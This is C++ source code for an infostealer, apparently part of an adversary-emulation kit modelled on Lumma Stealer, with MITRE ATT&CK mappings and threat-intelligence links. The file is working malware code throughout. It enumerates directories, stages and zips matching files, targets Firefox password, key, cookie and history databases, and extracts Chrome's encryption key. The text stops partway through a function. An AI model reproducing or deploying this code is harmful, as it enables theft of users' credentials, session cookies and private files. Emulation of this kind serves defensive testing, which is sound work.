/*
 * This file implements primary infostealer functionality - iterating through directories to steal
 * files of interest and sensitive browser files, compressing stolen files, and exfiltrating
 * the archives.
 */

#include "stealer.hpp"
#include "logger.hpp"
#include "cleanup.hpp"
#include "util.hpp"
#include "zip/zip.hpp"

// Sets the current task context task context by expanding
// any environment variables in the search directory, converting 
// the search path to NT format, and setting the absolute
// NT destination path for exfil
DWORD SetTaskContext(stealer_context* p_ctx, exfil_config* p_exfil_cfg) {
    // Prepend NT path prefix
    p_ctx->p_task_ctx->curr_search_dir[0] = L'\\';
    p_ctx->p_task_ctx->curr_search_dir[1] = L'?';
    p_ctx->p_task_ctx->curr_search_dir[2] = L'?';
    p_ctx->p_task_ctx->curr_search_dir[3] = L'\\';

    // Resolve any env variables in search directory
    if (0 == p_ctx->fp.fp_ExpandEnvironmentStringsW(
        p_exfil_cfg->search_path,
        p_ctx->p_task_ctx->curr_search_dir + 4,
        (sizeof(p_ctx->p_task_ctx->curr_search_dir) / sizeof(wchar_t)) - 4)) {
        DWORD result = p_ctx->fp.fp_GetLastError();
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to set task context. ExpandEnvironmentStringsW returned error code: %d"), result);
        return result;
    }

    // Get absolute exfil dest path
    ConcatPathn(p_exfil_cfg->dest_nt_path, p_ctx->nt_curr_dir, p_exfil_cfg->dest_path, sizeof(p_exfil_cfg->dest_nt_path) / sizeof(wchar_t));

    return ERROR_SUCCESS;
}

/*
 * SearchAndCollect:
 *      About:
 *          Iterates through the current task search directory and copies files of interest
 *          to the staging directory specified by the task context.
 *          Target file criteria depends on the search terms and search configurations.
 *          Will recurse up to the recursion level specified by the task context.
 *      Result:
 *          Number of files collected.
 *      MITRE ATT&CK Techniques:
 *          T1083: File and Directory Discovery
 *          T1119: Automated Collection
 *          T1005: Data from Local System
 *          T1074.001: Data Staged: Local Data Staging
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
DWORD SearchAndCollect(stealer_context* p_ctx, const exfil_config* p_exfil_cfg, int remaining_depth) {
    WideToNarrow(p_ctx->p_task_ctx->curr_search_dir, p_ctx->p_task_ctx->narrow_buf, sizeof(p_ctx->p_task_ctx->narrow_buf));
    AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Searching in %s. Remaining depth: %d"), p_ctx->p_task_ctx->narrow_buf, remaining_depth);
    DWORD total_collected = 0;
    DWORD result = ERROR_SUCCESS;

    // Open handle to directory
    gatekeeper::UNICODE_STRING64 nt_curr_dir_path(p_ctx->p_task_ctx->curr_search_dir);
    gatekeeper::OBJECT_ATTRIBUTES64 obj_attr(&nt_curr_dir_path);
    gatekeeper::IO_STATUS_BLOCK64 io_status_block;
    gatekeeper::HANDLE64 h_search_dir;
    NTSTATUS status = p_ctx->fp.fp_ZwCreateFile(
        &h_search_dir,
        FILE_LIST_DIRECTORY | SYNCHRONIZE,
        &obj_attr,
        &io_status_block,
        NULL,
        FILE_ATTRIBUTE_NORMAL,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        FILE_OPEN, // open existing only
        FILE_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT,
        NULL,
        0
    );
    if (!NT_SUCCESS(status)) {
        result = p_ctx->fp.fp_RtlNtStatusToDosError(status);
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to open handle to search directory. ZwCreateFile error code: %d"), result);
        return total_collected;
    }

    gatekeeper::IO_STATUS_BLOCK64 query_status_block;
    LPVOID buffer = NULL;
    uint64_t buf = 0ull;
    uint64_t buf_size = DIR_INFO_BUF_SIZE;
    uint64_t free_size = 0;
    status = p_ctx->fp.fp_ZwAllocateVirtualMemory(
        NtCurrentProcess(),
        &buf,
        0,
        &buf_size,
        MEM_RESERVE | MEM_COMMIT,
        PAGE_READWRITE
    );
    if (!NT_SUCCESS(status)) {
        result = p_ctx->fp.fp_RtlNtStatusToDosError(status);
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to allocate buffer for directory enumeration. ZwAllocateVirtualMemory returned: %d"), result);
        return total_collected;
    } else {
        buffer = reinterpret_cast<LPVOID>(buf);
    }
    status = p_ctx->fp.fp_ZwQueryDirectoryFile(
        h_search_dir,
        NULL,
        NULL,
        NULL,
        &query_status_block,
        buffer,
        DIR_INFO_BUF_SIZE,
        FileDirectoryInformation,
        false, // ReturnSingleEntry
        NULL, // all files
        true // RestartScan
    );
    if (query_status_block.Information == 0) {
        p_ctx->fp.fp_ZwClose(h_search_dir);
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Initial directory enumeration returned 0 bytes."));
        status = p_ctx->fp.fp_ZwFreeVirtualMemory(
            NtCurrentProcess(),
            &buf,
            &free_size,
            MEM_RELEASE
        );
        if (!NT_SUCCESS(status)) {
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to free buffer. ZwFreeVirtualMemory failed: %d"), p_ctx->fp.fp_RtlNtStatusToDosError(status));
        }
        return total_collected;
    } else if (!NT_SUCCESS(status)) {
        result = p_ctx->fp.fp_RtlNtStatusToDosError(status);
        p_ctx->fp.fp_ZwClose(h_search_dir);
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to initially enumerate directory. Error code: %d"), result);
        status = p_ctx->fp.fp_ZwFreeVirtualMemory(
            NtCurrentProcess(),
            &buf,
            &free_size,
            MEM_RELEASE
        );
        if (!NT_SUCCESS(status)) {
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to free buffer. ZwFreeVirtualMemory failed: %d"), p_ctx->fp.fp_RtlNtStatusToDosError(status));
        }
        return total_collected;
    }
    AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Initial directory enumeration returned %d bytes."), query_status_block.Information);

    // Process directory entries
    while (true) {
        gatekeeper::FILE_DIRECTORY_INFORMATION64* p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(buffer);
        ULONG offset = 0;
        do {
            size_t filename_len_wchar = p_entry_info->FileNameLength / sizeof(wchar_t);
            if (filename_len_wchar > MAX_PATH) {
                offset = p_entry_info->NextEntryOffset;
                p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
                continue;
            }

            // Get null-terminated version of filename
            pi_memcpy(p_ctx->p_task_ctx->filename_buf, p_entry_info->FileName, p_entry_info->FileNameLength);
            p_ctx->p_task_ctx->filename_buf[filename_len_wchar] = L'\0';

            // Skip curr/parent dirs
            if (wstrieq(L".", p_ctx->p_task_ctx->filename_buf) || wstrieq(L"..", p_ctx->p_task_ctx->filename_buf)) {
                offset = p_entry_info->NextEntryOffset;
                p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
                continue;
            }

            // Recurse into directory
            if (FILE_ATTRIBUTE_DIRECTORY == (p_entry_info->FileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                if (remaining_depth > 0) {
                    ConcatWStrn(
                        p_ctx->p_task_ctx->curr_search_dir,
                        L"\\",
                        sizeof(p_ctx->p_task_ctx->curr_search_dir) / sizeof(wchar_t)
                    );
                    ConcatWStrn(
                        p_ctx->p_task_ctx->curr_search_dir,
                        p_ctx->p_task_ctx->filename_buf,
                        sizeof(p_ctx->p_task_ctx->curr_search_dir) / sizeof(wchar_t)
                    );
                    total_collected += SearchAndCollect(
                        p_ctx,
                        p_exfil_cfg,
                        remaining_depth - 1
                    );

                    // Reset search directory to the current one
                    RemoveLastPathComponent(p_ctx->p_task_ctx->curr_search_dir);

                } else {
                    // Already hit max recursion
                    offset = p_entry_info->NextEntryOffset;
                    p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
                    continue;
                }
            } else {
                // Check if filename matches search terms and size restrictions
                if (p_exfil_cfg->max_file_size > 0) {
                    if (p_entry_info->EndOfFile.HighPart) {
                        // We do not accept files over MAXDWORD in size
                        offset = p_entry_info->NextEntryOffset;
                        p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
                        continue;
                    } else if (p_entry_info->EndOfFile.LowPart > p_exfil_cfg->max_file_size) {
                        offset = p_entry_info->NextEntryOffset;
                        p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
                        continue;
                    }
                }
                
                // Check filename against search terms
                for (int i = 0; i < p_exfil_cfg->num_search_terms; i++) {
                    if (FileNameMatchesSearchTerm(p_ctx->p_task_ctx->filename_buf, p_exfil_cfg->search_terms[i])) {
                        // Copy file
                        ConcatPathn(
                            p_ctx->p_task_ctx->copy_src_path,
                            p_ctx->p_task_ctx->curr_search_dir,
                            p_ctx->p_task_ctx->filename_buf,
                            sizeof(p_ctx->p_task_ctx->copy_src_path) / sizeof(wchar_t)
                        );
                        ConcatPathn(
                            p_ctx->p_task_ctx->copy_dst_path,
                            p_exfil_cfg->dest_nt_path,
                            p_ctx->p_task_ctx->filename_buf,
                            sizeof(p_ctx->p_task_ctx->copy_dst_path) / sizeof(wchar_t)
                        );

                        WideToNarrow(p_ctx->p_task_ctx->copy_src_path + 4, p_ctx->p_task_ctx->narrow_buf, sizeof(p_ctx->p_task_ctx->narrow_buf));
                        WideToNarrow(p_ctx->p_task_ctx->copy_dst_path + 4, p_ctx->p_task_ctx->narrow_buf2, sizeof(p_ctx->p_task_ctx->narrow_buf2));
                        AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Copying %s to %s."), p_ctx->p_task_ctx->narrow_buf, p_ctx->p_task_ctx->narrow_buf2);
                        result = CopyFileNative(
                            &(p_ctx->fp),
                            p_ctx->p_task_ctx->copy_src_path,
                            p_ctx->p_task_ctx->copy_dst_path,
                            p_ctx->copy_buf,
                            p_ctx->copy_buf_size
                        );
                        if (result != ERROR_SUCCESS) {
                            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to copy files: %d"), result);
                        } else {
                            total_collected++;
                        }
                        break;
                    }
                }
            }
            offset = p_entry_info->NextEntryOffset;
            p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
        } while (offset != 0);

        // Continue querying until we get back 0 results
        status = p_ctx->fp.fp_ZwQueryDirectoryFile(
            h_search_dir,
            NULL,
            NULL,
            NULL,
            &query_status_block,
            buffer,
            DIR_INFO_BUF_SIZE,
            FileDirectoryInformation,
            false, // ReturnSingleEntry
            NULL, // all files
            false // RestartScan
        );
        if (status == STATUS_NO_MORE_FILES) {
            AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Finished enumerating directory."));
            break;
        } else if (!NT_SUCCESS(status)) {
            result = p_ctx->fp.fp_RtlNtStatusToDosError(status);
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to continue to enumerate directory. Error code: %d"), result);
            break;
        } else if (query_status_block.Information == 0) {
            AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Finished enumerating directory."));
            break;
        } else {
            AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Continuing to enumerate directory. %d additional bytes returned."), query_status_block.Information);
        }
    }

    status = p_ctx->fp.fp_ZwFreeVirtualMemory(
        NtCurrentProcess(),
        &buf,
        &free_size,
        MEM_RELEASE
    );
    if (!NT_SUCCESS(status)) {
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to free buffer. ZwFreeVirtualMemory failed: %d"), p_ctx->fp.fp_RtlNtStatusToDosError(status));
    }
    p_ctx->fp.fp_ZwClose(h_search_dir);

    return total_collected;
}

/*
 * CompressToArchive:
 *      About:
 *          Creates a zip archive, specified by dst_zip, of the staging directory specified by src_dir.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise an error code.
 *      MITRE ATT&CK Techniques:
 *          T1560.002: Archive Collected Data: Archive via Library
 *      CTI:
 *          https://www.fortinet.com/blog/threat-research/lumma-variant-on-youtube
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
DWORD CompressToArchive(stealer_context* p_ctx, const wchar_t* src_dir, const wchar_t* dst_zip) {
    DWORD result = ERROR_SUCCESS;

    // Skip NT path prefix
    WideToNarrow(src_dir + 4, p_ctx->p_task_ctx->narrow_buf, sizeof(p_ctx->p_task_ctx->narrow_buf));
    WideToNarrow(dst_zip + 4, p_ctx->p_task_ctx->narrow_buf2, sizeof(p_ctx->p_task_ctx->narrow_buf2));

    // Initialize zip archive
    struct zip_t *zip = zip_open(&(p_ctx->fp), dst_zip, ZIP_DEFAULT_COMPRESSION_LEVEL, 'w');
    if (zip == NULL) {
        return FAIL_OPEN_ZIP;
    }

    gatekeeper::HANDLE64 h_src_dir;
    LPVOID buffer = NULL;
    LPCWSTR dst_zip_filename = PointerToLeaf(dst_zip);
    do {
        // Iterate through staging directory and add files to zip
        
        // Open handle to directory
        DWORD result;
        gatekeeper::UNICODE_STRING64 nt_dir_path(src_dir);
        gatekeeper::OBJECT_ATTRIBUTES64 obj_attr(&nt_dir_path);
        gatekeeper::IO_STATUS_BLOCK64 io_status_block;
        NTSTATUS status = p_ctx->fp.fp_ZwCreateFile(
            &h_src_dir,
            FILE_TRAVERSE | FILE_LIST_DIRECTORY | SYNCHRONIZE,
            &obj_attr,
            &io_status_block,
            NULL,
            FILE_ATTRIBUTE_NORMAL,
            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
            FILE_OPEN, // open existing only
            FILE_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT,
            NULL,
            0
        );
        if (!NT_SUCCESS(status)) {
            result = p_ctx->fp.fp_RtlNtStatusToDosError(status);
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to open handle to staging directory. ZwCreateFile error code: %d"), result);
            break;
        }

        gatekeeper::IO_STATUS_BLOCK64 query_status_block;
        buffer = malloc(DIR_INFO_BUF_SIZE);
        if (buffer == NULL) {
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to allocate buffer for directory enumeration."));
            result = ERROR_FAIL_ALLOCATE_DIR_ENUM_BUF;
            break;
        }
        status = p_ctx->fp.fp_ZwQueryDirectoryFile(
            h_src_dir,
            NULL,
            NULL,
            NULL,
            &query_status_block,
            buffer,
            DIR_INFO_BUF_SIZE,
            FileDirectoryInformation,
            false, // ReturnSingleEntry
            NULL, // all files
            true // RestartScan
        );
        if (!NT_SUCCESS(status)) {
            result = p_ctx->fp.fp_RtlNtStatusToDosError(status);
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to initially enumerate directory. Error code: %d"), result);
            result = ERROR_FAIL_ENUMERATE_DIR;
            break;
        } else if (query_status_block.Information == 0) {
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Initial directory enumeration returned 0 bytes."));
            result = ERROR_FAIL_ENUMERATE_DIR;
            break;
        }
        AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Initial directory enumeration returned %d bytes."), query_status_block.Information);

        // Process directory entries
        while (true) {
            gatekeeper::FILE_DIRECTORY_INFORMATION64* p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(buffer);
            ULONG offset = 0;
            AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Iterating through staging dir."));
            do {
                size_t filename_len_wchar = p_entry_info->FileNameLength / sizeof(wchar_t);
            
                // Only zip files
                if (FILE_ATTRIBUTE_DIRECTORY == (p_entry_info->FileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                    offset = p_entry_info->NextEntryOffset;
                    p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
                    continue;
                }
                
                if (filename_len_wchar > MAX_PATH) {
                    offset = p_entry_info->NextEntryOffset;
                    p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
                    continue;
                }
                // Get null-terminated version of filename
                pi_memcpy(p_ctx->p_task_ctx->filename_buf, p_entry_info->FileName, p_entry_info->FileNameLength);
                p_ctx->p_task_ctx->filename_buf[filename_len_wchar] = L'\0';

                // Skip the zip file itself
                if (wstrieq(dst_zip_filename, p_ctx->p_task_ctx->filename_buf)) {
                    offset = p_entry_info->NextEntryOffset;
                    p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
                    continue;
                }

                // Zip the file
                ConcatPathn(
                    p_ctx->p_task_ctx->copy_src_path,
                    src_dir,
                    p_ctx->p_task_ctx->filename_buf,
                    sizeof(p_ctx->p_task_ctx->copy_src_path) / sizeof(wchar_t)
                );
                // Path of file to zip, skip NT path prefix
                WideToNarrow(p_ctx->p_task_ctx->copy_src_path + 4, p_ctx->p_task_ctx->narrow_buf, sizeof(p_ctx->p_task_ctx->narrow_buf));
                AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Zipping %s."), p_ctx->p_task_ctx->narrow_buf);

                // Zip entry name
                WideToNarrow(p_ctx->p_task_ctx->filename_buf, p_ctx->p_task_ctx->narrow_buf2, sizeof(p_ctx->p_task_ctx->narrow_buf2));

                int zip_result = zip_entry_open(zip, p_ctx->p_task_ctx->narrow_buf2);
                if (zip_result) {
                    AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to open zip entry %s: %d."), p_ctx->p_task_ctx->narrow_buf2, zip_result);
                }
                zip_result = zip_entry_fwrite(zip, p_ctx->p_task_ctx->copy_src_path);
                if (zip_result) {
                    AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to write zip entry: %d."), zip_result);
                }
                zip_entry_close(zip);

                offset = p_entry_info->NextEntryOffset;
                p_entry_info = (gatekeeper::FILE_DIRECTORY_INFORMATION64*)(((uint8_t*)p_entry_info) + offset);
            } while (offset != 0);

            // Continue querying until we get back 0 results
            status = p_ctx->fp.fp_ZwQueryDirectoryFile(
                h_src_dir,
                NULL,
                NULL,
                NULL,
                &query_status_block,
                buffer,
                DIR_INFO_BUF_SIZE,
                FileDirectoryInformation,
                false, // ReturnSingleEntry
                NULL, // all files
                false // RestartScan
            );
            if (status == STATUS_NO_MORE_FILES) {
                AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Finished enumerating directory."));
                break;
            } else if (!NT_SUCCESS(status)) {
                result = p_ctx->fp.fp_RtlNtStatusToDosError(status);
                AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to continue to enumerate directory. Error code: %d"), result);
                break;
            } else if (query_status_block.Information == 0) {
                AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Finished enumerating directory."));
                break;
            } else {
                AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Continuing to enumerate directory. %d additional bytes returned."), query_status_block.Information);
            }
        }
    } while (false);

    if (buffer != NULL)
        free(buffer);

    if (HANDLE(h_src_dir) != NULL)
        p_ctx->fp.fp_ZwClose(h_src_dir);

    zip_close(zip);

    return result;
}

/*
 * CollectFiles:
 *      About:
 *          Creates the staging directory using the path specified by the exfiltration config, then iterates 
 *          through the current task search directory and copies files of interest
 *          to the staging directory.
 *          Target file criteria depends on the search terms and search configurations.
 *          Will recurse up to the recursion level specified by the task context.
 *      Result:
 *          ERROR_SUCCESS on successful staging directory creation, otherwise error code.
 *          Note that even if 0 files are successfully collected after staging directory
 *          creation, the function will still return ERROR_SUCCESS.
 *      MITRE ATT&CK Techniques:
 *          T1083: File and Directory Discovery
 *          T1119: Automated Collection
 *          T1005: Data from Local System
 *          T1074.001: Data Staged: Local Data Staging
 *          T1552.001: Unsecured Credentials: Credentials In Files
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
DWORD CollectFiles(stealer_context* p_ctx, exfil_config* p_exfil_cfg, PDWORD num_collected, bool create_staging_dir) {
    WideToNarrow(p_ctx->p_task_ctx->curr_search_dir, p_ctx->p_task_ctx->narrow_buf, sizeof(p_ctx->p_task_ctx->narrow_buf));
    AesLogger::LogInfo(&(p_ctx->log_ctx), XOR_LIT("Collection starting search path (expanded): %s."), p_ctx->p_task_ctx->narrow_buf);

    DWORD result = ERROR_SUCCESS;

    // Create staging directory
    if (create_staging_dir) {
        result = CreateDirectories(&(p_ctx->fp), p_exfil_cfg->dest_nt_path);
        if (result != ERROR_SUCCESS) {
            AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to create staging dir: %d"), result);
            return result;
        }
        WideToNarrow(p_exfil_cfg->dest_nt_path, p_ctx->p_task_ctx->narrow_buf, sizeof(p_ctx->p_task_ctx->narrow_buf));
        AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Created staging dir %s"), p_ctx->p_task_ctx->narrow_buf);
        p_exfil_cfg->created_staging_dir = true;
    }

    // Search target directory for each search term and copy files of interest to staging directory
    *num_collected = SearchAndCollect(p_ctx, p_exfil_cfg, p_exfil_cfg->depth);
    return result;
}

#ifndef COMPILE_FOR_PROTECTIONS
/*
 * StealFromFirefoxBasedBrowser:
 *      About:
 *          (Detections scenario variant only). 
 *          Creates the staging directory using the path specified by the exfiltration config, then
 *          collects the following FireFox browser files and copies them to the staging directory:
 *              - key4.db (password key)
 *              - logins.json (passwords)
 *              - cert9.db (certificates)
 *              - formhistory.sqlite (autocomplete history)
 *              - cookies.sqlite (cookies)
 *              - places.sqlite (browsing history)
 *      Result:
 *          ERROR_SUCCESS if searching was attempted, otherwise error code.
 *          Note that even if 0 files are successfully collected after staging directory
 *          creation, the function will still return ERROR_SUCCESS.
 *      MITRE ATT&CK Techniques:
 *          T1555.003: Credentials from Password Stores: Credentials from Web Browsers
 *          T1539: Steal Web Session Cookie
 *          T1217: Browser Information Discovery
 *          T1074.001: Data Staged: Local Data Staging
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
DWORD StealFromFirefoxBasedBrowser(stealer_context* p_ctx, exfil_config* p_exfil_cfg, PDWORD num_collected) {
    // Set up target file names to exfiltrate from browser data
    if (!AddSearchTerm(p_exfil_cfg, XOR_WIDE_LIT(L"key4.db"))) { // password key
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to steal from firefox-based browser. Max search terms reached."));
        return FAIL_MAX_SEARCH_TERMS_REACHED;
    }
    if (!AddSearchTerm(p_exfil_cfg, XOR_WIDE_LIT(L"logins.json"))) { // passwords
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to steal from firefox-based browser. Max search terms reached."));
        return FAIL_MAX_SEARCH_TERMS_REACHED;
    }
    if (!AddSearchTerm(p_exfil_cfg, XOR_WIDE_LIT(L"cert9.db"))) { // certificates
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to steal from firefox-based browser. Max search terms reached."));
        return FAIL_MAX_SEARCH_TERMS_REACHED;
    }
    if (!AddSearchTerm(p_exfil_cfg, XOR_WIDE_LIT(L"formhistory.sqlite"))) { // Autocomplete history
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to steal from firefox-based browser. Max search terms reached."));
        return FAIL_MAX_SEARCH_TERMS_REACHED;
    }
    if (!AddSearchTerm(p_exfil_cfg, XOR_WIDE_LIT(L"cookies.sqlite"))) { // cookies
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to steal from firefox-based browser. Max search terms reached."));
        return FAIL_MAX_SEARCH_TERMS_REACHED;
    }
    if (!AddSearchTerm(p_exfil_cfg, XOR_WIDE_LIT(L"places.sqlite"))) { // browsing history
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to steal from firefox-based browser. Max search terms reached."));
        return FAIL_MAX_SEARCH_TERMS_REACHED;
    }
    p_exfil_cfg->max_file_size = BASE_MAX_FILE_SIZE;
    p_exfil_cfg->depth = 1; // only need to search in profiles subdirectory
    p_exfil_cfg->num_collected = 0;

    return CollectFiles(p_ctx, p_exfil_cfg, num_collected, true);
}
#endif // COMPILE_FOR_PROTECTIONS

/*
 * ParseChromeKey:
 *      About:
 *          (Protections scenario variant only). 
 *          Extracts the Chrome key from the local state file JSON blob.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *      MITRE ATT&CK Techniques:
 *          T1555.003: Credentials from Password Stores: Credentials from Web Browsers
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
DWORD ParseChromeKey(const char* json_blob, char* buf) {
    // Lazy JSON parse
    const char* os_crypt_field = PointerToSubstr(json_blob, CHROME_OS_CRYPT_KEY_FIELD);
    if (os_crypt_field == nullptr) {
        return ERROR_MALFORMED_LOCAL_STATE;
    }
    const char* enc_key_field = PointerToSubstr(os_crypt_field + strlen(CHROME_OS_CRYPT_KEY_FIELD), CHROME_ENCRYPTED_KEY_FIELD);
    if (enc_key_field == nullptr) {
        return ERROR_MALFORMED_LOCAL_STATE;
    }
    const char* base = enc_key_field + strlen(CHROME_ENCRYPTED_KEY_FIELD);
    int curr_index = _advance_whitespace(base, 0);
    if (base[curr_index] != ':') {
        return ERROR_MALFORMED_LOCAL_STATE;
    }
    curr_index = _advance_whitespace(base, curr_index + 1);
    if (base[curr_index] != '"') {
        return ERROR_MALFORMED_LOCAL_STATE;
    }
    curr_index++;
    for (int i = 0; base[curr_index + i] != '"'; i++) {
        if (base[curr_index + i] == '\0') {
            return ERROR_MALFORMED_LOCAL_STATE;
        }
        buf[i] = base[curr_index + i];
    }
    return ERROR_SUCCESS;
}

#ifdef COMPILE_FOR_PROTECTIONS
/*
 * ObtainChromeEncryptionKey:
 *      About:
 *          (Protections scenario variant only). 
 *          Extracts the key from the Local State Chrome file, decodes it using the
 *          CryptStringToBinaryA API call, decrypts it using the CryptUnprotectData API
 *          call, and saves the decrypted key in the db.bin file in the staging directory.
 *      Result:
 *          ERROR_SUCCESS on success, otherwise error code.
 *      MITRE ATT&CK Techniques:
 *          T1555.003: Credentials from Password Stores: Credentials from Web Browsers
 *      CTI:
 *          https://www.microsoft.com/en-us/security/blog/2025/05/21/lumma-stealer-breaking-down-the-delivery-techniques-and-capabilities-of-a-prolific-infostealer/
 *          https://securityscorecard.com/wp-content/uploads/2024/01/Whitepaper-Revisiting-Heavens-Gate-With-Lumma-Stealer.pdf
 *          https://www.trellix.com/blogs/research/a-deep-dive-into-the-latest-version-of-lumma-infostealer/
 *          https://www.welivesecurity.com/en/eset-research/eset-takes-part-global-operation-disrupt-lumma-stealer/
 */
DWORD ObtainChromeEncryptionKey(stealer_context* p_ctx, exfil_config* p_exfil_cfg) {
    DWORD result = CreateDirectories(&(p_ctx->fp), p_exfil_cfg->dest_nt_path);
    if (result != ERROR_SUCCESS) {
        AesLogger::LogError(&(p_ctx->log_ctx), XOR_LIT("Failed to create staging dir: %d"), result);
        return result;
    }
    AesLogger::LogDebug(&(p_ctx->log_ctx), XOR_LIT("Created staging dir."));
    p_exfil_cfg->created_staging_dir = true;

    // Open Local State file in search directory
    ConcatPathn(
        p_ctx->p_task_ctx->copy_src_path,
        p_ctx->p_task_ctx->curr_search_dir,
        XOR_WIDE_LIT(L"Local State"),
        sizeof(p_ctx->p_task_ctx->copy_src_path) / sizeof(wchar_t)
    );

    gatekeeper::UNICODE_STRING64 nt_state_file_path(p_ctx->p_task_ctx->copy_src_path);
    gatekeeper::OBJECT_ATTRIBUTES64 obj_attr(&nt_state_file_path);
    gatekeeper::IO_STATUS_BLOCK64 io_status_block;
    gatekeeper::HANDLE64 h_local_state;
    NTSTATUS status = p_ctx->fp.fp_ZwCreateFile(
        &h_local_state,
        FILE_GENERIC_READ,
        &obj_attr,
        &io_status_block,
        NULL,
        FILE_ATTRIBUTE_NORMAL,
        FILE_SHARE_READ,
        FILE_OPEN, // open existing only
